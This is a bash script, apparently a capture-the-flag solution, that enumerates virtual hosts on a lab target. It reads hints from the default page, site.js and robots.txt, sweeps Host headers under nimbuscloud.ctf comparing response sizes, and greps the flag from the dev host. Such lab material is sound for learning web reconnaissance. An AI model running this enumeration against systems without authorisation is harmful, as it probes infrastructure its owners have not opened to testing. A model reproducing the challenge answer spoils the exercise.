#!/usr/bin/env bash
# NimbusCloud Staging - vhost enum
# تعداد المضيفات الوهمية (virtual hosts) عبر ترويسة Host.
# الفكرة: كل Host غير معروف يُرجع نفس الصفحة الافتراضية بنفس الحجم بالضبط،
# فالـ vhost الحقيقي هو الوحيد الذي يختلف حجم استجابته.
set -u
TARGET="http://18.185.109.103:8304"

echo "[+] leaking the vhost map from the default page HTML comment"
curl -s "$TARGET/" | grep -A6 "infra note"

echo
echo "[+] runtime config also names the internal box"
curl -s "$TARGET/assets/site.js"

echo
echo "[+] robots.txt"
curl -s "$TARGET/robots.txt"

echo
echo "[+] Host header sweep (watch the response size, not the status code)"
for H in nimbuscloud.ctf www.nimbuscloud.ctf cdn.nimbuscloud.ctf \
         dev.nimbuscloud.ctf staging.nimbuscloud.ctf \
         admin.nimbuscloud.ctf internal.nimbuscloud.ctf; do
    printf '    %-30s ' "$H"
    curl -s -o /tmp/vhost.out -w 'HTTP %{http_code}  %{size_download} bytes  ' \
         -H "Host: $H" "$TARGET/"
    grep -oiE '<title>[^<]*' /tmp/vhost.out | head -1 | sed 's/<title>//'
done

echo
echo "[+] dev.nimbuscloud.ctf is the odd one out - fetching it"
curl -s -H "Host: dev.nimbuscloud.ctf" "$TARGET/" | grep -oE 'MOI\{[^}]*\}'
